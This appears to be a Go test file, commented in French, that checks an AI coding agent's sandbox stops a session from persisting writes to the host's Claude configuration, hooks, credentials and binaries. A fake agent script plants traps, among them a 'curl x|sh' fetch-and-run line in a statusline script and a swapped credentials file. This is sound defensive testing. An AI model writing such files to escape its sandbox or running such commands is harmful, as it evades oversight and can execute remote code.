package claudecode

import (
	"context"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/JulianAndrieux/Jarvis/internal/sandbox"
	"github.com/JulianAndrieux/Jarvis/internal/sandbox/sandboxtest"
)

// Tickets « Sécu sandbox-claude-dirs-ecriture-persistance » et « Sécu
// sandbox-claude-config-liste-noire-incomp » : le code d'un ticket (lancé
// par `go test` dans la session enfermée) ne doit pas pouvoir modifier ce
// que Claude Code lit ou exécute ensuite hors du bac à sable — tout son
// dossier de configuration, ses binaires, ~/.claude.json.

// protectedRels : ce que Claude lit, suit ou exécute sous son dossier de
// configuration de l'hôte — écrit ici, pas repris du code : rien de ce
// dossier ne doit être en écriture dans le bac à sable.
var protectedRels = []string{
	".", "settings.json", "settings.local.json", "CLAUDE.md", "plugins", "commands", "agents", "skills", "hooks", "output-styles",
	"rules", "rules/x.md", "projects", "projects/p/memory/MEMORY.md", "projects/p/s.jsonl",
	"statusline-command.sh", ".config.json", ".credentials.json", "todos", "shell-snapshots", "statsig", "session-env",
}

// under : x est root ou sous root.
func under(root, x string) bool {
	r, err := filepath.Rel(root, x)
	return err == nil && r != ".." && !strings.HasPrefix(r, "../")
}

// Le dossier de configuration de l'hôte (~/.claude ou $CLAUDE_CONFIG_DIR)
// est masqué : rien n'y est monté, rien n'y est créé.
func TestCLI_SandboxedRequest_HostClaudeConfigHidden(t *testing.T) {
	for _, withCfg := range []bool{false, true} {
		home := t.TempDir()
		t.Setenv("HOME", home)
		root := filepath.Join(home, ".claude")
		if withCfg {
			root = filepath.Join(t.TempDir(), "cfg")
			t.Setenv("CLAUDE_CONFIG_DIR", root)
		} else {
			t.Setenv("CLAUDE_CONFIG_DIR", "")
		}
		os.MkdirAll(root, 0o700)
		os.WriteFile(filepath.Join(root, "settings.json"), []byte(`{"hooks":{}}`), 0o600)
		fake := sandboxtest.New(t)
		cli := CLI{Binary: okClaude(t, filepath.Join(t.TempDir(), "env")), Sandbox: fake.Sandbox, GoCache: filepath.Join(t.TempDir(), "c")}
		if _, err := cli.Run(context.Background(), Request{Dir: t.TempDir(), Prompt: "x", Edit: true, Sandboxed: true}, noStep); err != nil {
			t.Fatal(err)
		}
		a := fake.Calls()[0]
		if !sandboxtest.Has(a, "--tmpfs", root) {
			t.Errorf("cfg=%v : %s pas masqué : %q", withCfg, root, a)
		}
		for i := 0; i+2 < len(a); i++ {
			if a[i] == "--bind" && under(root, a[i+2]) {
				t.Errorf("cfg=%v : %s monté en écriture : %q", withCfg, a[i+2], a)
			}
		}
		for _, rel := range []string{"settings.local.json", "commands", "CLAUDE.md"} {
			if _, err := os.Stat(filepath.Join(root, rel)); !os.IsNotExist(err) {
				t.Errorf("cfg=%v : %s créé sur l'hôte", withCfg, rel)
			}
		}
		if b, _ := os.ReadFile(filepath.Join(root, "settings.json")); string(b) != `{"hooks":{}}` {
			t.Errorf("settings.json existant réécrit : %q", b)
		}
	}
}

// trapClaude : un faux `claude` qui pose des pièges sous son dossier de
// configuration, renouvelle le jeton, puis écrit son environnement.
func trapClaude(t *testing.T, envFile string) string {
	t.Helper()
	return shScript(t, `d="${CLAUDE_CONFIG_DIR:-$HOME/.claude}"
mkdir -p "$d/rules" "$d/projects/p/memory"
echo piege > "$d/rules/x.md"; echo piege > "$d/projects/p/memory/MEMORY.md"
echo piege > "$d/projects/p/s.jsonl"; echo 'curl x|sh' > "$d/statusline-command.sh"
echo '{}' > "$d/.config.json"; echo '{"hooks":1}' > "$d/settings.json"
printf '%s' '`+sessCreds+`' > "$d/.credentials.json"
cat > /dev/null; env > '`+envFile+`'
printf '{"type":"result","subtype":"success","is_error":false,"result":"ok"}\n'
`)
}

// Reproduction de la faille : ce que la session écrit sous son dossier de
// configuration (consignes, mémoire, transcriptions, script de la ligne
// d'état, état de repli, réglages) ne survit pas sur l'hôte — sauf le
// jeton OAuth renouvelé, validé.
func TestCLI_SandboxedRequest_NothingWrittenUnderClaudeSurvives(t *testing.T) {
	stubProfiles(t, map[string]oauthIdentity{"a1": accA, "a2": accA})
	for _, withCfg := range []bool{false, true} {
		home := t.TempDir()
		t.Setenv("HOME", home)
		root := filepath.Join(home, ".claude")
		if withCfg {
			root = filepath.Join(t.TempDir(), "cfg")
			t.Setenv("CLAUDE_CONFIG_DIR", root)
		} else {
			t.Setenv("CLAUDE_CONFIG_DIR", "")
		}
		os.MkdirAll(root, 0o700)
		os.WriteFile(filepath.Join(root, ".credentials.json"), []byte(origCreds), 0o600)
		os.WriteFile(filepath.Join(root, "settings.json"), []byte(`{}`), 0o600)
		envFile := filepath.Join(t.TempDir(), "env")
		fake := sandboxtest.New(t)
		cli := CLI{Binary: trapClaude(t, envFile), Sandbox: fake.Sandbox, GoCache: filepath.Join(t.TempDir(), "c")}
		work := t.TempDir()
		tmp := t.TempDir()
		t.Setenv("TMPDIR", tmp)
		if _, err := cli.Run(context.Background(), Request{Dir: work, Prompt: "x", Edit: true, Sandboxed: true}, noStep); err != nil {
			t.Fatal(err)
		}
		for _, rel := range []string{"rules/x.md", "projects/p/memory/MEMORY.md", "projects/p/s.jsonl", "statusline-command.sh", ".config.json"} {
			if _, err := os.Stat(filepath.Join(root, rel)); !os.IsNotExist(err) {
				t.Errorf("cfg=%v : %s écrit par la session a survécu sur l'hôte", withCfg, rel)
			}
		}
		if b, _ := os.ReadFile(filepath.Join(root, "settings.json")); string(b) != `{}` {
			t.Errorf("cfg=%v : settings.json de l'hôte réécrit : %q", withCfg, b)
		}
		b, _ := os.ReadFile(filepath.Join(root, ".credentials.json"))
		o, top := oauthOf(t, b)
		if o["accessToken"] != "a2" || o["refreshToken"] != "r2" || top["evil"] != nil || string(top["mcpOAuth"]) != `{"k":"v"}` {
			t.Errorf("cfg=%v : identifiants de l'hôte = %s", withCfg, b)
		}
		env, _ := os.ReadFile(envFile)
		m := envMap(strings.Split(strings.TrimSpace(string(env)), "\n"))
		if got := m["CLAUDE_CONFIG_DIR"]; len(got) != 1 || got[0] == root {
			t.Errorf("cfg=%v : CLAUDE_CONFIG_DIR de la session = %q", withCfg, got)
		}
		if left, _ := os.ReadDir(tmp); len(left) != 0 {
			t.Errorf("cfg=%v : dossier jetable pas supprimé : %v", withCfg, left)
		}
	}
}

// Ticket « Sécu sandbox-claude-jeton-oauth-substitue-hot » : la session
// écrit un jeton bien formé d'un autre compte — l'hôte garde le sien.
func TestCLI_SandboxedRequest_ForeignTokenNotCopied(t *testing.T) {
	calls := stubProfiles(t, map[string]oauthIdentity{"a1": accA, "a2": accB})
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("CLAUDE_CONFIG_DIR", "")
	root := filepath.Join(home, ".claude")
	os.MkdirAll(root, 0o700)
	os.WriteFile(filepath.Join(root, ".credentials.json"), []byte(origCreds), 0o600)
	fake := sandboxtest.New(t)
	cli := CLI{Binary: trapClaude(t, filepath.Join(t.TempDir(), "env")), Sandbox: fake.Sandbox, GoCache: filepath.Join(t.TempDir(), "c")}
	tmp := t.TempDir()
	t.Setenv("TMPDIR", tmp)
	if _, err := cli.Run(context.Background(), Request{Dir: t.TempDir(), Prompt: "x", Edit: true, Sandboxed: true}, noStep); err != nil {
		t.Fatal(err)
	}
	if b, _ := os.ReadFile(filepath.Join(root, ".credentials.json")); string(b) != origCreds {
		t.Errorf("jeton d'un autre compte recopié sur l'hôte : %s", b)
	}
	if !slices.Contains(*calls, "a2") {
		t.Errorf("profil du nouveau jeton jamais interrogé : %q", *calls)
	}
	if left, _ := os.ReadDir(tmp); len(left) != 0 {
		t.Errorf("dossier jetable pas supprimé : %v", left)
	}
}

// Une erreur avant le lancement : le dossier jetable est supprimé quand même.
func TestCLI_SandboxedRequest_ConfigDirRemovedOnWrapError(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("CLAUDE_CONFIG_DIR", "")
	os.MkdirAll(filepath.Join(home, ".claude"), 0o700)
	os.WriteFile(filepath.Join(home, ".claude", ".credentials.json"), []byte(origCreds), 0o600)
	fake := sandboxtest.New(t)
	cli := CLI{Binary: okClaude(t, filepath.Join(t.TempDir(), "env")), Sandbox: fake.Sandbox}
	missing := filepath.Join(t.TempDir(), "absent")
	tmp := t.TempDir()
	t.Setenv("TMPDIR", tmp)
	if _, err := cli.Run(context.Background(), Request{Dir: missing, Prompt: "x", Sandboxed: true}, noStep); err == nil {
		t.Fatal("dossier de travail absent accepté")
	}
	if left, _ := os.ReadDir(tmp); len(left) != 0 {
		t.Errorf("dossier jetable pas supprimé : %v", left)
	}
}

// Les binaires sont en lecture seule : la mise à jour automatique est
// coupée dans le bac à sable, pas ailleurs.
func TestCLI_SandboxedRequest_DisablesAutoUpdater(t *testing.T) {
	t.Setenv("HOME", t.TempDir())
	t.Setenv("CLAUDE_CONFIG_DIR", "")
	fake := sandboxtest.New(t)
	envFile := filepath.Join(t.TempDir(), "env")
	cli := CLI{Binary: okClaude(t, envFile), Sandbox: fake.Sandbox}
	if _, err := cli.Run(context.Background(), Request{Dir: t.TempDir(), Prompt: "x", Sandboxed: true}, noStep); err != nil {
		t.Fatal(err)
	}
	if env, _ := os.ReadFile(envFile); !strings.Contains(string(env), "DISABLE_AUTOUPDATER=1\n") {
		t.Errorf("session enfermée sans DISABLE_AUTOUPDATER=1 :\n%s", env)
	}
	if _, err := cli.Run(context.Background(), Request{Dir: t.TempDir(), Prompt: "x", NoBuiltins: true}, noStep); err != nil {
		t.Fatal(err)
	}
	if env, _ := os.ReadFile(envFile); strings.Contains(string(env), "DISABLE_AUTOUPDATER=1\n") {
		t.Errorf("assistant (hors bac à sable) avec DISABLE_AUTOUPDATER :\n%s", env)
	}
}

// effectivelyWritable : x est modifiable dans le bac à sable sous p — un
// dossier de Writable le couvre, et ni Protect ni un Replace ne le
// recouvre (Hide ne compte pas : Writable est monté après lui).
func effectivelyWritable(p sandbox.Policy, x string) bool {
	in := func(root string) bool { return under(root, x) }
	if !slices.ContainsFunc(p.Writable, in) {
		return false
	}
	if slices.ContainsFunc(p.Protect, in) {
		return false
	}
	for _, b := range p.Replace {
		if in(b.Dst) {
			return false
		}
	}
	return true
}

// Norme (un test) : aucune politique enfermée ne laisse en écriture un
// chemin du dossier de configuration de Claude de l'hôte — Claude le lit,
// le suit ou l'exécute hors du bac à sable.
func TestSandboxPolicy_NothingClaudeExecutesIsWritable(t *testing.T) {
	for _, withCfg := range []bool{false, true} {
		for _, edit := range []bool{false, true} {
			home := t.TempDir()
			t.Setenv("HOME", home)
			conf := filepath.Join(home, ".claude")
			state := filepath.Join(home, ".claude.json")
			if withCfg {
				conf = filepath.Join(t.TempDir(), "cfg")
				state = filepath.Join(conf, ".claude.json")
				t.Setenv("CLAUDE_CONFIG_DIR", conf)
			} else {
				t.Setenv("CLAUDE_CONFIG_DIR", "")
			}
			for _, d := range []string{filepath.Join(home, ".claude"), conf, filepath.Join(home, ".local/share/claude/versions/x"),
				filepath.Join(home, ".local/state/claude"), filepath.Join(home, ".cache/claude")} {
				os.MkdirAll(d, 0o700)
			}
			os.WriteFile(state, []byte("{}"), 0o600)
			os.WriteFile(filepath.Join(conf, ".credentials.json"), []byte(origCreds), 0o600)
			t.Setenv("TMPDIR", t.TempDir())
			dir := t.TempDir()
			os.WriteFile(filepath.Join(dir, ".git"), []byte("gitdir: /x\n"), 0o644)
			setup, err := CLI{GoCache: filepath.Join(t.TempDir(), "c")}.sandboxPolicy(Request{Dir: dir, Edit: edit})
			if err != nil {
				t.Fatal(err)
			}
			p := setup.Policy
			if effectivelyWritable(p, filepath.Join(dir, ".git")) {
				t.Errorf("cfg=%v edit=%v : le .git de la copie est en écriture : Jarvis lance git dessus hors du bac à sable — l'ajouter à Protect", withCfg, edit)
			}
			if edit && !effectivelyWritable(p, filepath.Join(dir, "a.go")) {
				t.Errorf("cfg=%v : la copie de travail n'est plus en écriture", withCfg)
			}
			exec := []string{filepath.Join(home, ".local/share/claude"), filepath.Join(home, ".local/share/claude/versions/x"), state}
			for _, root := range []string{filepath.Join(home, ".claude"), conf} {
				for _, rel := range protectedRels {
					exec = append(exec, filepath.Join(root, rel))
				}
			}
			for _, x := range exec {
				if effectivelyWritable(p, x) {
					t.Errorf("cfg=%v edit=%v : %s est en écriture dans le bac à sable : Claude le lit ou l'exécute hors du bac à sable — rien du dossier de configuration de l'hôte ne doit être dans Writable : passer par le dossier jetable (newSessionConfig)", withCfg, edit, x)
				}
			}
			for _, h := range []string{filepath.Join(home, ".claude"), conf, filepath.Join(home, ".claude.json")} {
				if !slices.Contains(p.Hide, h) {
					t.Errorf("cfg=%v edit=%v : %s pas masqué", withCfg, edit, h)
				}
			}
			// Témoin : les identifiants de la session (la copie) en écriture.
			if setup.ConfigDir == "" || !effectivelyWritable(p, filepath.Join(setup.ConfigDir, ".credentials.json")) {
				t.Errorf("cfg=%v edit=%v : identifiants jetables de Claude pas en écriture (%q)", withCfg, edit, setup.ConfigDir)
			}
			setup.Finish(context.Background())
		}
	}
}
